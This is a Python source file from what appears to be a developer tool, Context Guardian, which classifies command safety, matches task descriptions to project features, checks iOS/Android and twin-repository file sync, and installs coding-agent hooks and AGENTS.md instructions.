def _inspect_command_safety(command: str, project: Path | None = None) -> dict[str, Any]:
    """Classify a command; with a project, package scripts are read as well."""
    trimmed = command.strip()
    scripts = package_scripts(project) if project is not None else None
    segments, doubt = _scan_shell(trimmed)
    if not segments:
        return {
            "command": trimmed,
            "tier": "requires-approval",
            "safe_to_auto_run": False,
            "reasons": ["Empty command"],
            "segments": [],
        }
    if doubt == UNCLOSED_QUOTE:
        return {
            "command": trimmed,
            "tier": "requires-approval",
            "safe_to_auto_run": False,
            "reasons": [doubt],
            "segments": [{"command": trimmed, "tier": "requires-approval", "reasons": [doubt]}],
        }

    verdicts = []
    for segment in segments:
        try:
            verdicts.append((segment, _classify_segment(segment, scripts, project)))
        except RecursionError:
            verdicts.append((segment, {"tier": "requires-approval", "reasons": ["Nested too deeply to read"]}))
    if doubt:
        verdicts.append((trimmed, {"tier": "requires-approval", "reasons": [doubt]}))
    worst = max(verdicts, key=lambda item: TIER_ORDER[item[1]["tier"]])[1]["tier"]

    reasons: list[str] = []
    for segment, verdict in verdicts:
        if verdict["tier"] != worst:
            continue
        for reason in verdict["reasons"]:
            label = reason if len(verdicts) == 1 else f"{reason} (`{segment}`)"
            if label not in reasons:
                reasons.append(label)

    return {
        "command": trimmed,
        "tier": worst,
        "safe_to_auto_run": worst == "safe",
        "reasons": sorted(reasons),
        "segments": [
            {"command": segment, "tier": verdict["tier"], "reasons": sorted(verdict["reasons"])}
            for segment, verdict in verdicts
        ],
    }


# Words that say nothing about which feature is meant: grammar, "fix the app", and
# the folders every project has. English and Turkish, without accents.
GENERIC_INTENT_WORDS = frozenset(
    """
    the and for with from into onto that this these those when where while what which who how why not but are was
    were is it its in on of to an be by or as at if so do does my our your we you me all any some can should would
    must have has had there then than also only after before please
    fix add make change changed changes bug new use using want need work working
    app apps src source sources lib libs package packages component components screen screens page pages view views
    feature features service services module modules util utils helper helpers hook hooks common shared main index
    folder folders context invariant invariants md mdx ts tsx js jsx mjs cjs json py swift kt java go rs dart
    ve veya ile icin bir bu su o da de mi mu ne nasil neden cok daha gibi sonra once olan olarak var yok lutfen
    ekle duzelt degistir yap hata sorun yeni uygulama uygulamada ekran ekrani sayfa
    """.split()
)
INTENT_FEATURE_LIMIT = 3


def _normalized_intent_terms(value: str) -> set[str]:
    """Return lightweight lexical variants without language-model dependencies."""
    # `Ödeme` and `ödeme` find a feature or folder called `odeme`.
    raw_terms = {token for token in re.findall(r"[^\W_]+", _latin_letters(value)) if len(token) >= 2}
    normalized = set(raw_terms)
    for term in raw_terms:
        if len(term) > 4 and term.endswith("ies"):
            normalized.add(term[:-3] + "y")
        if len(term) > 4 and term.endswith("es"):
            normalized.add(term[:-2])
        if len(term) > 3 and term.endswith("s"):
            normalized.add(term[:-1])
    return normalized


def route_task_intent(
    project: Path,
    profile: dict[str, Any],
    intent_text: str,
    *,
    map_data: dict[str, Any] | None = None,
    validation_level: str = "quick",
) -> dict[str, Any]:
    project = project.expanduser().resolve()
    said = _normalized_intent_terms(intent_text)

    # A word that every feature has in its id, triggers or notes (`app/` when the
    # code lives there) tells none of them apart.
    words_of = {
        f["id"]: _normalized_intent_terms(
            " ".join([f["id"], *f.get("triggers", []), *f.get("references", []), *f.get("invariants", [])])
        )
        for f in profile.get("features", [])
    }
    everywhere = set.intersection(*words_of.values()) if len(words_of) > 1 else set()
    tokens = said - GENERIC_INTENT_WORDS - everywhere

    features_by_id = {f["id"]: f for f in profile.get("features", [])}
    scored_features: list[tuple[int, dict[str, Any], list[str]]] = []

    for feature in profile.get("features", []):
        feat_id = feature["id"]
        matched_terms: set[str] = set()
        score = 0

        # Check feature ID keywords
        feat_id_tokens = _normalized_intent_terms(feat_id)
        # A feature called just `screens` can only be meant by that word.
        named = said if feat_id_tokens <= GENERIC_INTENT_WORDS else tokens
        direct_matches = named & feat_id_tokens
        if direct_matches:
            score += len(direct_matches) * 5
            matched_terms.update(direct_matches)

        # Check triggers
        for trig in feature.get("triggers", []):
            trig_tokens = _normalized_intent_terms(trig)
            trig_matches = tokens & trig_tokens
            if trig_matches:
                score += len(trig_matches) * 2
                matched_terms.update(trig_matches)

        # Check references/invariants names
        for ref in feature.get("references", []) + feature.get("invariants", []):
            ref_tokens = _normalized_intent_terms(ref)
            ref_matches = tokens & ref_tokens
            if ref_matches:
                score += len(ref_matches)
                matched_terms.update(ref_matches)

        if score > 0:
            scored_features.append((score, feature, sorted(matched_terms)))

    scored_features.sort(key=lambda x: (-x[0], x[1]["id"]))
    # Only what fits best: a list with half of the features on it selects nothing.
    best = scored_features[0][0] if scored_features else 0
    scored_features = [item for item in scored_features if item[0] * 2 >= best][:INTENT_FEATURE_LIMIT]

    selected_by_id: dict[str, dict[str, Any]] = {}
    references: set[str] = set(profile.get("global_invariants", []))
    validation: set[str] = set()

    for score, feat, terms in scored_features:
        fid = feat["id"]
        selected_by_id[fid] = {
            "id": fid,
            "matched_by": ["intent"],
            "intent_score": score,
            "matched_terms": terms,
        }
        references.update(feat.get("references", []))
        references.update(feat.get("invariants", []))
        validation.update(feat.get("validation", []))

    # Transitive dependencies
    dep_queue = list(selected_by_id.keys())
    visited_deps = set(dep_queue)
    while dep_queue:
        curr_id = dep_queue.pop(0)
        curr_def = features_by_id.get(curr_id)
        if not curr_def:
            continue
        for dep_id in curr_def.get("depends_on", []):
            dep_def = features_by_id.get(dep_id)
            if not dep_def:
                continue
            if dep_id in selected_by_id:
                if "dependency" not in selected_by_id[dep_id]["matched_by"]:
                    selected_by_id[dep_id]["matched_by"].append("dependency")
            else:
                selected_by_id[dep_id] = {
                    "id": dep_id,
                    "matched_by": ["dependency"],
                    "intent_score": 0,
                    "matched_terms": [f"depends on {curr_id}"],
                }
                references.update(dep_def.get("references", []))
                references.update(dep_def.get("invariants", []))
                validation.update(dep_def.get("validation", []))
            if dep_id not in visited_deps:
                visited_deps.add(dep_id)
                dep_queue.append(dep_id)

    # Candidate source files from map or triggers
    candidate_files: set[str] = set()
    if map_data is not None:
        for node in map_data.get("nodes", []):
            if (node.get("kind") == "file" and node.get("path")
                    and _safe_repository_path(project, node["path"])):
                p = node["path"]
                path_tokens = _normalized_intent_terms(p)
                if tokens & path_tokens:
                    candidate_files.add(p)
            elif node.get("kind") == "symbol" and node.get("name"):
                sname = node["name"].lower()
                if any(t in sname for t in tokens if len(t) > 3):
                    if node.get("path"):
                        candidate_files.add(node["path"])

    commands = profile.get("commands", {}) if isinstance(profile.get("commands"), dict) else {}
    quick_cmds = commands.get("quick", [])
    full_cmds = commands.get("full", [])

    validation_plan: list[dict[str, Any]] = []
    seen_plan_cmds: set[str] = set()

    if validation_level in ("quick", "all"):
        for cmd in quick_cmds:
            if cmd not in seen_plan_cmds:
                validation_plan.append(
                    {
                        "command": cmd,
                        "source": "global-quick",
                        "level": "quick",
                        "safety": command_safety(cmd, profile, project),
                    }
                )
                seen_plan_cmds.add(cmd)
    if validation_level in ("full", "all"):
        for cmd in full_cmds:
            if cmd not in seen_plan_cmds:
                validation_plan.append(
                    {
                        "command": cmd,
                        "source": "global-full",
                        "level": "full",
                        "safety": command_safety(cmd, profile, project),
                    }
                )
                seen_plan_cmds.add(cmd)

    for feat_id, feat_entry in selected_by_id.items():
        feat_def = features_by_id.get(feat_id, {})
        for cmd in feat_def.get("validation", []):
            if cmd not in seen_plan_cmds:
                validation_plan.append(
                    {
                        "command": cmd,
                        "source": f"feature:{feat_id}",
                        "level": "feature",
                        "safety": command_safety(cmd, profile, project),
                    }
                )
                seen_plan_cmds.add(cmd)

    read, outside = split_by_location(project, references)
    return {
        "status": "ok",
        "app_id": profile["app_id"],
        "intent": intent_text,
        **({} if selected_by_id else {"note": (
            "No feature matches this description. Words are compared with feature ids, triggers and note names, "
            f"without translation; pick the feature from `triggers` in {PROFILE_RELATIVE_PATH.as_posix()} instead."
        )}),
        "matched_features": list(selected_by_id.values()),
        "candidate_files_count": len(candidate_files),
        "candidate_files": sorted(candidate_files)[:REPORT_PATH_LIMIT],
        "read": read,
        **({"read_outside_project": outside} if outside else {}),
        "feature_validation": sorted(validation),
        "validation_plan": validation_plan,
    }


def detect_cross_platform_twins(all_files: list[str]) -> list[dict[str, Any]]:
    files_set = set(all_files)
    twins: list[dict[str, Any]] = []
    seen_pairs: set[frozenset[str]] = set()

    for f in all_files:
        norm = f.replace("\\", "/")
        # 1. Extension twins: .ios.tsx / .android.tsx
        for ext_pattern in (r"\.ios\.", r"\.android\."):
            if re.search(ext_pattern, norm, re.IGNORECASE):
                counterpart = (
                    re.sub(r"\.ios\.", ".android.", norm, flags=re.IGNORECASE)
                    if ".ios." in norm.lower()
                    else re.sub(r"\.android\.", ".ios.", norm, flags=re.IGNORECASE)
                )
                if counterpart in files_set and counterpart != norm:
                    pair = frozenset([norm, counterpart])
                    if pair not in seen_pairs:
                        seen_pairs.add(pair)
                        ios_file = norm if ".ios." in norm.lower() else counterpart
                        android_file = counterpart if ".ios." in norm.lower() else norm
                        twins.append(
                            {
                                "id": f"twin:{ios_file}",
                                "kind": "platform-extension",
                                "members": [
                                    {"platform": "ios", "path": ios_file},
                                    {"platform": "android", "path": android_file},
                                ],
                            }
                        )

        # 2. Directory twins: ios/... <-> android/...
        if norm.startswith("ios/") or "/ios/" in norm:
            counterpart = norm.replace("ios/", "android/", 1)
            possible_counterparts = [counterpart]
            if counterpart.endswith(".swift"):
                possible_counterparts.append(counterpart[:-6] + ".kt")
            for c in possible_counterparts:
                if c in files_set and c != norm:
                    pair = frozenset([norm, c])
                    if pair not in seen_pairs:
                        seen_pairs.add(pair)
                        twins.append(
                            {
                                "id": f"twin:{norm}",
                                "kind": "platform-directory",
                                "members": [
                                    {"platform": "ios", "path": norm},
                                    {"platform": "android", "path": c},
                                ],
                            }
                        )

    return sorted(twins, key=lambda t: t["id"])


def _is_same_as_before(data: bytes, path: str, committed: dict[str, str], baseline: dict[str, Any]) -> bool:
    """Whether `data` is what `path` held when the change began."""
    recorded = {**(baseline.get("untracked_hashes") or {}), **(baseline.get("dirty_hashes") or {})}
    if path in recorded:
        return recorded[path] == _content_hash([data])
    object_id = committed.get(path, "")
    algorithm = hashlib.sha256 if len(object_id) == 64 else hashlib.sha1
    versions = [data]
    if not _is_binary(data):  # the commit can hold other line endings than the files on disk
        unix = data.replace(b"\r\n", b"\n")
        versions += [unix, unix.replace(b"\n", b"\r\n")]
    return object_id in {algorithm(b"blob %d\0" % len(version) + version).hexdigest() for version in versions}


def compare_twin_project(
    project: Path, changed_files: list[str], profile: dict[str, Any], baseline: dict[str, Any] | None
) -> dict[str, Any]:
    """Files that were the same in the twin project and were changed only here.

    The two applications of one product often live in two repositories that share
    most files. A file counts as shared when the twin still has what this project
    had before the change, so nothing has to be listed, and a file that differs
    on purpose never comes up. The twin is only read.
    """
    name = profile["twin_project"]
    twin = project.parent / PurePosixPath(name).name
    if twin.is_symlink() or not twin.is_dir():
        return {"path": name, "status": "not-found", "changed_only_here": []}
    baseline = baseline or {"commit": "HEAD"}
    try:
        committed = _committed_files(project, baseline.get("commit") or _head_commit(project))
    except GitError as exc:
        return {"path": name, "status": "unknown", "reason": str(exc), "changed_only_here": []}
    only_here: list[str] = []
    for path in changed_files:
        if any(path_matches(path, pattern) for pattern in profile.get("intentional_differences", [])):
            continue
        counterpart = twin / path
        try:
            if (
                not _safe_repository_path(twin, path) or not counterpart.is_file()
                or counterpart.stat().st_size > BASELINE_HASH_FILE_BYTES
            ):
                continue
            data = counterpart.read_bytes()
        except OSError:
            continue
        if (
            _is_same_as_before(data, path, committed, baseline)
            and _sha256_file(project / path) != _content_hash([data])
        ):
            only_here.append(path)
    return {"path": name, "status": "compared", "changed_only_here": only_here}


def analyze_twin_synchronization(
    project: Path,
    changed_files: list[str],
    profile: dict[str, Any] | None = None,
    all_repo_files: list[str] | None = None,
    baseline: dict[str, Any] | None = None,
) -> dict[str, Any]:
    project = project.expanduser().resolve()
    inventory_error: str | None = None
    if all_repo_files is None:
        # Keep the library API usable with synthetic paths supplied by callers and
        # tests; CLI usage still inventories the real repository.
        if not project.is_dir():
            all_repo_files = list(changed_files)
        else:
            try:
                all_repo_files, _ = repository_files(project)
            except MapError as exc:
                all_repo_files, inventory_error = list(changed_files), str(exc)

    twins = detect_cross_platform_twins(all_repo_files)
    changed_set = {p.replace("\\", "/") for p in changed_files}
    intentional_patterns = profile.get("intentional_differences", []) if profile else []

    unsynchronized: list[dict[str, Any]] = []
    synchronized: list[dict[str, Any]] = []
    intentional: list[dict[str, Any]] = []

    for twin in twins:
        members = twin["members"]
        paths = [m["path"] for m in members]
        touched = [p for p in paths if p in changed_set]
        untouched = [p for p in paths if p not in changed_set]

        if not touched:
            continue

        if not untouched:
            synchronized.append(twin)
        else:
            is_intentional = any(
                any(path_matches(p, pat) for pat in intentional_patterns)
                for p in paths
            )
            if is_intentional:
                intentional.append({**twin, "touched": touched, "untouched": untouched})
            else:
                unsynchronized.append(
                    {
                        **twin,
                        "touched": touched,
                        "untouched": untouched,
                        "message": f"Touched {', '.join(touched)} but counterpart {', '.join(untouched)} was not modified",
                    }
                )

    compared = None
    if profile and "twin_project" in profile:
        compared = compare_twin_project(project, sorted(changed_set), profile, baseline)
        only_here = compared.pop("changed_only_here")
        if only_here:
            name = compared["path"]
            unsynchronized.append(
                {
                    "id": f"twin-project:{name}",
                    "kind": "twin-project",
                    "members": [{"platform": project.name, "path": "."}, {"platform": PurePosixPath(name).name, "path": name}],
                    "touched": only_here[:REPORT_PATH_LIMIT],
                    "untouched": [f"{name}/{path}" for path in only_here[:REPORT_PATH_LIMIT]],
                    "message": f"{len(only_here)} file(s) that were the same in {name} changed only here: "
                               f"{', '.join(only_here[:ISSUE_LIST_LIMIT])}{_more(len(only_here))}",
                }
            )

    return {
        "status": "ok",
        **({"twin_project": compared} if compared else {}),
        **({"inventory_error": inventory_error} if inventory_error else {}),
        "total_twins_count": len(twins),
        "active_twins_count": len(synchronized) + len(unsynchronized) + len(intentional),
        "synchronized_count": len(synchronized),
        "intentional_count": len(intentional),
        "unsynchronized_count": len(unsynchronized),
        "unsynchronized_twins": unsynchronized,
        "synchronized_twins": synchronized,
        "intentional_twins": intentional,
    }


def _write_json_atomic(path: Path, data: dict[str, Any], *, compact: bool = False) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    handle, temporary_name = tempfile.mkstemp(
        prefix=f".{path.name}.", suffix=".tmp", dir=path.parent
    )
    try:
        with os.fdopen(handle, "w", encoding="utf-8") as temporary:
            layout: dict[str, Any] = {"separators": (",", ":")} if compact else {"indent": 2}
            # `json.dump` writes piece by piece, many times slower for a large map.
            temporary.write(json.dumps(data, ensure_ascii=False, **layout) + "\n")
        os.replace(temporary_name, path)
    except BaseException:
        try:
            os.unlink(temporary_name)
        except FileNotFoundError:
            pass
        raise


def _load_settings_object(path: Path) -> dict[str, Any]:
    if not path.exists():
        return {}
    try:
        value = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError) as exc:
        raise MapError(f"cannot safely merge runtime settings {path}: {_read_problem(exc)}") from exc
    if not isinstance(value, dict):
        raise MapError(f"runtime settings must contain a JSON object: {path}")
    return value


MANAGED_HOOK_NAMES = {"context-guardian-start", "context-guardian-finish"}
# Handlers written before the CLI existed ran this script by absolute path; they
# are still recognised so `upgrade` replaces them instead of adding a second one.
LEGACY_CONNECTOR_SCRIPT_NAME = "runtime_connector.py"
MANAGED_HOOK_COMMAND = re.compile(rf"(^|[\s/\\]){re.escape(CLI_COMMAND)}(\.exe)?\s+hook(\s|$)")
# Claude Code measures hook timeouts in seconds, Gemini CLI in milliseconds. The
# same 60000 was written to both, which gave Claude Code a 16-hour timeout.
CLAUDE_HOOK_TIMEOUT_SECONDS = 60
GEMINI_HOOK_TIMEOUT_MS = 60_000
GITIGNORE_START = "# context-guardian:start"
GITIGNORE_END = "# context-guardian:end"
GITIGNORE_ENTRIES = (
    ".app-context/runs/",
    ".app-context/findings.json",
    ".app-context/watcher.json",
    ".app-context/generated/",
)
AGENTS_START = "<!-- context-guardian:start -->"
AGENTS_END = "<!-- context-guardian:end -->"


# The names `--agent` takes in `bootstrap` and `install`, and what people call them.
AGENT_IDS = ("claude-code", "gemini-cli", "cursor", "github-copilot", "agents")
AGENT_ALIASES = {
    "claude": "claude-code", "gemini": "gemini-cli", "copilot": "github-copilot",
    **dict.fromkeys(("codex", "cline", "opencode", "zed", "warp", "amp"), "agents"),
}
HOOK_RUNTIMES = ("claude-code", "gemini-cli")


def agent_id(value: str) -> str:
    name = value.strip().lower()
    return AGENT_ALIASES.get(name, name)


def hook_command(runtime: str, event: str) -> str:
    """The hook command written into a project's runtime settings.

    It names the installed CLI only: no path, no interpreter, no shell syntax,
    so the same committed line works on every machine and in sh, bash, or
    PowerShell. The project comes from the runtime's own environment
    (`CLAUDE_PROJECT_DIR`, `GEMINI_PROJECT_DIR`, or the working directory).

    On a machine without the CLI the shell exits 127. Both Claude Code and
    Gemini CLI treat any exit code other than 0 and 2 as a non-blocking error:
    they show a warning and the agent carries on, unchecked.
    """
    return f"{CLI_COMMAND} hook --runtime {runtime} --event {event}"


def _is_managed_handler(handler: Any) -> bool:
    if not isinstance(handler, dict):
        return False
    if handler.get("name") in MANAGED_HOOK_NAMES:
        return True
    command = handler.get("command")
    return isinstance(command, str) and (
        LEGACY_CONNECTOR_SCRIPT_NAME in command or MANAGED_HOOK_COMMAND.search(command) is not None
    )


def _merge_hook_into_settings(settings: dict[str, Any], event: str, handler: dict[str, Any], path: Path) -> None:
    """Install exactly one managed handler for `event`, preserving everything else.

    Managed handlers are recognised by name *or* by the connector script in
    their command, so handlers written by older versions (and handlers whose
    non-standard `name` field was dropped) are replaced rather than duplicated.
    The handler keeps its position when one already exists.
    """
    hooks = settings.setdefault("hooks", {})
    if not isinstance(hooks, dict):
        raise MapError(f"runtime settings hooks must be an object: {path}")
    event_groups = hooks.setdefault(event, [])
    if not isinstance(event_groups, list):
        raise MapError(f"runtime hook event must be an array: {path}#{event}")

    placed = False
    merged_groups: list[Any] = []
    for group in event_groups:
        if not isinstance(group, dict) or not isinstance(group.get("hooks"), list):
            merged_groups.append(group)
            continue
        handlers: list[Any] = []
        for existing in group["hooks"]:
            if _is_managed_handler(existing):
                if not placed:
                    handlers.append(handler)
                    placed = True
                continue
            handlers.append(existing)
        if handlers:
            merged_groups.append({**group, "hooks": handlers})
    if not placed:
        merged_groups.append({"hooks": [handler]})
    hooks[event] = merged_groups


def _settings_has_managed_hooks(settings: dict[str, Any]) -> bool:
    hooks = settings.get("hooks")
    if not isinstance(hooks, dict):
        return False
    for groups in hooks.values():
        if not isinstance(groups, list):
            continue
        for group in groups:
            if isinstance(group, dict) and isinstance(group.get("hooks"), list):
                if any(_is_managed_handler(h) for h in group["hooks"]):
                    return True
    return False


def _hook_specs() -> list[dict[str, Any]]:
    return [
        {
            "runtime": "claude-code",
            "path": Path(".claude/settings.json"),
            "events": [
                ("UserPromptSubmit", {"type": "command", "command": hook_command("claude-code", "UserPromptSubmit"), "timeout": CLAUDE_HOOK_TIMEOUT_SECONDS}),
                ("Stop", {"type": "command", "command": hook_command("claude-code", "Stop"), "timeout": CLAUDE_HOOK_TIMEOUT_SECONDS}),
            ],
        },
        {
            "runtime": "gemini-cli",
            "path": Path(".gemini/settings.json"),
            "events": [
                ("BeforeAgent", {"type": "command", "name": "context-guardian-start", "command": hook_command("gemini-cli", "BeforeAgent"), "timeout": GEMINI_HOOK_TIMEOUT_MS}),
                ("AfterAgent", {"type": "command", "name": "context-guardian-finish", "command": hook_command("gemini-cli", "AfterAgent"), "timeout": GEMINI_HOOK_TIMEOUT_MS}),
            ],
        },
    ]


# A folder that holds several onboarded applications, for example the iOS and the
# Android repository of one product. An agent session opened there never reads the
# hooks of the applications below it, so the folder gets the same hooks and a list
# of the applications they cover.
WORKSPACE_RELATIVE_PATH = Path(".context-guardian-workspace.json")
WORKSPACE_SEARCH_DEPTH = 3
WORKSPACE_PROJECT_LIMIT = 20


def workspace_projects(workspace: Path) -> list[Path]:
    """The application folders a workspace file lists; [] without one."""
    try:
        data = json.loads((workspace / WORKSPACE_RELATIVE_PATH).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return []
    entries = data.get("projects") if isinstance(data, dict) else None
    projects: list[Path] = []
    root = workspace.resolve()
    for entry in entries if isinstance(entries, list) else []:
        if not isinstance(entry, str):
            continue
        project = (root / entry).resolve()
        # The list is a file anyone can edit; it never leads outside its folder.
        if root in project.parents and project not in projects:
            projects.append(project)
    return projects[:WORKSPACE_PROJECT_LIMIT]


def _find_onboarded_projects(folder: Path, depth: int = WORKSPACE_SEARCH_DEPTH) -> list[Path]:
    found: list[Path] = []
    try:
        children = sorted(child for child in folder.iterdir() if child.is_dir() and not child.is_symlink())
    except OSError:
        return found
    for child in children:
        if child.name.startswith(".") or child.name in EXCLUDED_DIRECTORY_NAMES | OUTPUT_DIRECTORY_NAMES:
            continue
        if (child / PROFILE_RELATIVE_PATH).is_file():
            found.append(child)
        elif depth > 1:
            found.extend(_find_onboarded_projects(child, depth - 1))
    return found


def _is_home_or_above(folder: Path) -> bool:
    if folder == Path(folder.anchor):
        return True
    try:
        home = Path.home().resolve()
        return any(folder == path or folder.samefile(path) for path in (home, *home.parents))
    except (OSError, RuntimeError):
        return False


def bootstrap_workspace(
    workspace: Path, *, agents: list[str] | None = None, dry_run: bool = False
) -> dict[str, Any]:
    """Install hooks in a folder above onboarded applications. Safe to repeat."""
    workspace = workspace.expanduser().resolve()
    runtimes = [runtime for runtime in HOOK_RUNTIMES if not agents or runtime in agents]
    if not runtimes:
        raise ProfileError(f"a workspace has hooks only for {' and '.join(HOOK_RUNTIMES)}")
    if _is_home_or_above(workspace):
        # `~/.claude/settings.json` is the user's own configuration: hooks there run in every project.
        raise ProfileError(f"{workspace} is your home folder or contains it; choose the folder that holds the applications")
    if (workspace / PROFILE_RELATIVE_PATH).is_file():
        raise ProfileError(f"{workspace} is an application itself; use bootstrap --project")
    projects = _find_onboarded_projects(workspace)[:WORKSPACE_PROJECT_LIMIT]
    if not projects:
        raise ProfileError(
            f"no onboarded application below {workspace}; run `{CLI_COMMAND} bootstrap --project <application>` first"
        )
    listed = [project.relative_to(workspace).as_posix() for project in projects]
    path = project_write_path(workspace, WORKSPACE_RELATIVE_PATH)
    old_text = read_shared_text(path)
    if old_text is not None:
        old_text = old_text.replace("\r\n", "\n")
    # A file that cannot be merged stops here, before anything is written.
    actions = install_runtime_hooks(workspace, runtimes=runtimes, dry_run=True)
    if not dry_run:
        actions = install_runtime_hooks(workspace, runtimes=runtimes)
    new_text = json.dumps({"schema_version": 1, "projects": listed}, ensure_ascii=False, indent=2) + "\n"
    actions.append({
        "target": str(WORKSPACE_RELATIVE_PATH),
        "change": _write_text_if_changed(path, new_text, old_text, dry_run),
    })
    return {
        "status": "ok", "workspace": str(workspace), "dry_run": dry_run, "projects": listed, "actions": actions,
    }


def _write_text_if_changed(path: Path, new_text: str, old_text: str | None, dry_run: bool) -> str:
    if old_text == new_text:
        return "unchanged"
    if not dry_run:
        path.parent.mkdir(parents=True, exist_ok=True)
        # Text from `read_shared_text` still has its own line endings.
        with path.open("w", encoding="utf-8", newline=None if old_text is None else "") as target:
            target.write(new_text)
    return "create" if old_text is None else "update"


def install_runtime_hooks(
    project: Path,
    *,
    only_existing: bool = False,
    dry_run: bool = False,
    runtimes: list[str] | None = None,
) -> list[dict[str, Any]]:
    actions: list[dict[str, Any]] = []
    for spec in _hook_specs():
        if runtimes is not None and spec["runtime"] not in runtimes:
            continue
        settings_path = project_write_path(project, spec["path"])
        settings = _load_settings_object(settings_path)
        old_text = settings_path.read_text(encoding="utf-8") if settings_path.is_file() else None
        if only_existing and not _settings_has_managed_hooks(settings):
            actions.append({"target": str(spec["path"]), "change": "not-installed"})
            continue
        for event, handler in spec["events"]:
            _merge_hook_into_settings(settings, event, handler, settings_path)
        new_text = json.dumps(settings, ensure_ascii=False, indent=2) + "\n"
        if old_text is not None:
            try:
                if json.loads(old_text) == settings:
                    new_text = old_text
            except json.JSONDecodeError:
                pass
        if new_text != old_text and not dry_run:
            _write_json_atomic(settings_path, settings)
            change = "create" if old_text is None else "update"
        else:
            change = "unchanged" if new_text == old_text else ("create" if old_text is None else "update")
        actions.append({"target": str(spec["path"]), "runtime": spec["runtime"], "change": change})
    return actions


def read_shared_text(path: Path) -> str | None:
    """A text file the project shares with Context Guardian, line endings as they are; None without one."""
    if not path.is_file():
        return None
    try:
        with path.open(encoding="utf-8", newline="") as source:
            return source.read()
    except (OSError, ValueError) as exc:
        raise MapError(f"cannot read {path}: {_read_problem(exc)}") from exc


def line_ending(text: str) -> str:
    return "\r\n" if text.count("\r\n") * 2 > text.count("\n") else "\n"


def split_managed_block(text: str, start: str, end: str, path: Path) -> tuple[str, str] | None:
    """The text before and after the managed block; None without a block."""
    if start not in text and end not in text:
        return None
    prefix, _, remainder = text.partition(start)
    _, closed, suffix = remainder.partition(end)
    if not closed:
        raise MapError(
            f"the Context Guardian block in {path} is damaged: it must begin with `{start}` and end with "
            f"`{end}`. Repair or delete the block, then run the command again"
        )
    return prefix, suffix


def codex_instruction_block() -> str:
    engine = CLI_COMMAND
    return (
        f"{AGENTS_START}\n"
        "## Context Guardian\n\n"
        "For tasks that change application code (skip for text, comment or docs-only edits), "
        "from the repository root:\n\n"
        f"1. `{engine} begin --project .` and keep the returned `run_id`.\n"
        "2. Before editing, read the files listed under `global_invariants` in `.app-context/profile.json` and the\n"
        "   feature note that covers the files you will change (`triggers` in the same file maps files to notes).\n"
        f"3. Before the final response: `{engine} finish --project . --run <run_id>`.\n"
        "   - `allow`: no issue. If `untouched_features` is not empty, those features use the code you changed:\n"
        "     check them before you answer.\n"
        "   - `retry`: your change to `.app-context/profile.json` broke it or added a disallowed command; correct that\n"
        "     change and run `finish` again.\n"
        "   - `report` with `user_action_required`: tell the user the findings and ask before changing anything.\n"
        "   - `error`: nothing could be checked; tell the user why.\n\n"
        "If the command is missing, tell the user and continue without it.\n"
        f"{AGENTS_END}"
    )


def merge_codex_instructions(
    project: Path,
    *,
    only_existing: bool = False,
    dry_run: bool = False,
) -> dict[str, Any]:
    agents_path = project_write_path(project, Path("AGENTS.md"))
    existing = read_shared_text(agents_path)
    text = existing or ""
    around = split_managed_block(text, AGENTS_START, AGENTS_END, agents_path)
    if only_existing and around is None:
        return {"target": "AGENTS.md", "change": "not-installed"}
    end = line_ending(text)
    block = codex_instruction_block().replace("\n", end)
    if around is not None:
        prefix, suffix = around
        merged = (prefix.rstrip() + end * 2 if prefix.strip() else "") + block + suffix
    else:
        merged = text.rstrip() + (end * 2 if text.strip() else "") + block + end
    change = _write_text_if_changed(agents_path, merged, existing, dry_run)
    return {"target": "AGENTS.md", "runtime": "codex", "change": change}


def merge_gitignore(project: Path, *, dry_run: bool = False) -> dict[str, Any]:
    """Keep per-turn bookkeeping out of commits.

    Entries the project already ignores (line for line, or through a broader
    `.app-context/` rule) are not repeated; the managed block holds only what
    is missing and disappears when nothing is.
    """
    path = project_write_path(project, Path(".gitignore"))
    existing = read_shared_text(path)
    text = existing or ""
    around = split_managed_block(text, GITIGNORE_START, GITIGNORE_END, path)
    prefix, suffix = around or (text, "")
    outside = prefix + suffix
    lines = {line.strip().lstrip("/") for line in outside.splitlines()}
    broad = {".app-context", ".app-context/", ".app-context/*", ".app-context/**"}
    needed = [] if lines & broad else [e for e in GITIGNORE_ENTRIES if e not in lines and e.rstrip("/") not in lines]
    end = line_ending(text)
    block = end.join([GITIGNORE_START, *needed, GITIGNORE_END]) if needed else ""
    if around is not None:
        if block:
            merged = prefix + block + suffix
        else:
            merged = prefix.rstrip("\r\n") + (end if prefix.strip() else "") + suffix.lstrip("\r\n")
    elif block:
        merged = text.rstrip("\r\n") + (end * 2 if text.strip() else "") + block + end
    else:
        merged = text
    if existing is None and not merged:
        return {"target": ".gitignore", "change": "unchanged"}
    change = _write_text_if_changed(path, merged, existing, dry_run)
    return {"target": ".gitignore", "change": change}


# Latin letters that Unicode does not split into a base letter and an accent.
LATIN_LETTERS = str.maketrans({
    "ı": "i", "ß": "ss", "æ": "ae", "œ": "oe", "ø": "o", "ł": "l", "đ": "d", "ð": "d", "þ": "th",
})


def _latin_letters(value: str) -> str:
    """`Ödeme` -> `odeme`; letters of other scripts stay as they are."""
    decomposed = unicodedata.normalize("NFKD", value.lower().translate(LATIN_LETTERS))
    return "".join(letter for letter in decomposed if not unicodedata.combining(letter))


def _sanitize_identifier(value: str, fallback: str) -> str:
    cleaned = re.sub(r"[^a-z0-9]+", "-", _latin_letters(value)).strip("-")
    return cleaned or fallback


def _feature_identifier(folder: str) -> str:
    """A feature id for any folder name; empty only when the name has no letter or digit.

    A name in another script cannot be spelled with the letters an id allows, so
    a short code keeps such folders apart; their triggers show the real name.
    """
    if not any(letter.isalnum() and not letter.isascii() for letter in _latin_letters(folder)):
        return _sanitize_identifier(folder, "")
    code = hashlib.sha256(unicodedata.normalize("NFC", folder).encode("utf-8", "replace")).hexdigest()[:6]
    return f"{_sanitize_identifier(folder, 'folder')}-{code}"


def detect_package_manager(project: Path) -> str:
    if (project / "pnpm-lock.yaml").is_file():
        return "pnpm"
    if (project / "yarn.lock").is_file():
        return "yarn"
    if (project / "bun.lockb").is_file() or (project / "bun.lock").is_file():
        return "bun"
    return "npm"


def package_scripts(project: Path) -> dict[str, str] | None:
    """package.json scripts; None when there is no package.json."""
    path = project / "package.json"
    if not path.is_file():
        return None
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return {}
    scripts = data.get("scripts") if isinstance(data, dict) else None
    if not isinstance(scripts, dict):
        return {}
